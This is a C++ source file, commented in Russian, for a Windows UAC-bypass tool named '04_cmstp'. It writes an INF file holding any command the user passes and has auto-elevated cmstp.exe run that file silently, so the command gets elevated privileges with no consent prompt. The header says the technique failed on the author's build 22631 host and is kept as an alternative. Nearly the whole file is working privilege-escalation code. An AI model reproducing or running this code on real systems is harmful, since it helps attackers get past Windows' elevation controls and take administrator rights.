// 04_cmstp — автоподъём через INF-файл cmstp.exe
//
// cmstp.exe (Connection Manager) объявлен auto-elevated в манифесте и умеет
// исполнять команды из INF-секций RunPreSetupCommands. Классический обход:
// скармливаем ему INF с командой.
//
// НА ЭТОМ ХОСТЕ НЕ СРАБОТАЛ: cmstp завершается с кодом 0, но секции
// RunPreSetupCommands не исполняются (проверено, файл-маркер не появился).
// Возможно, из-за сборки 22631/HOME. Оставлено как альтернатива.
//
// Сборка: build.cmd
// Использование: cmstp_bypass.exe "whoami /groups > C:\out.txt"

#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <io.h>
#include <fcntl.h>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "advapi32.lib")

int wmain(int argc, wchar_t **argv)
{
    SetConsoleOutputCP(CP_UTF8);
    _setmode(_fileno(stdout), _O_U8TEXT);
    std::wstring payload;
    for (int i = 1; i < argc; ++i)
    {
        if (!payload.empty()) payload += L' ';
        payload += argv[i];
    }
    if (payload.empty())
        payload = L"C:\\Windows\\System32\\cmd.exe";

    wchar_t tempDir[MAX_PATH] = { 0 };
    GetTempPathW(MAX_PATH, tempDir);
    std::wstring inf = std::wstring(tempDir) + L"cmstp_bypass.inf";

    std::wstring body;
    body += L"[Version]\r\n";
    body += L"Signature=\"$Windows NT$\"\r\n";
    body += L"AdvancedINF=2.5\r\n";
    body += L"Provider=UacBypass\r\n\r\n";
    body += L"[DefaultInstall]\r\n";
    body += L"RunPreSetupCommands=RunCmd\r\n";
    body += L"CustomDestination=CustomDest\r\n\r\n";
    body += L"[RunCmd]\r\n";
    body += payload + L"\r\n\r\n";
    body += L"[CustomDest]\r\n";
    body += L"40770,48004 = %11%\\cmstp.exe, 0\r\n";

    HANDLE f = CreateFileW(inf.c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE)
    {
        wprintf(L"[-] не могу создать %ls: %lu\n", inf.c_str(), GetLastError());
        return 1;
    }
    DWORD w = 0;
    WriteFile(f, body.c_str(), static_cast<DWORD>(body.size() * sizeof(wchar_t)), &w, nullptr);
    CloseHandle(f);

    wprintf(L"[*] INF: %ls\n", inf.c_str());
    wprintf(L"[*] запускаю cmstp /s\n");

    std::wstring cl = L"/s \"" + inf + L"\"";
    std::vector<wchar_t> buf(cl.begin(), cl.end());
    buf.push_back(0);

    STARTUPINFOW si{};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    BOOL ok = CreateProcessW(L"C:\\Windows\\System32\\cmstp.exe", buf.data(),
                             nullptr, nullptr, FALSE, 0, nullptr, nullptr, &si, &pi);
    if (!ok)
    {
        wprintf(L"[-] CreateProcess cmstp: %lu\n", GetLastError());
        DeleteFileW(inf.c_str());
        return 1;
    }
    WaitForSingleObject(pi.hProcess, 15000);
    DWORD code = 0;
    GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    wprintf(L"[*] cmstp завершился, код %lu\n", code);

    DeleteFileW(inf.c_str());
    wprintf(L"[*] проверь результат команды вручную\n");
    return 0;
}
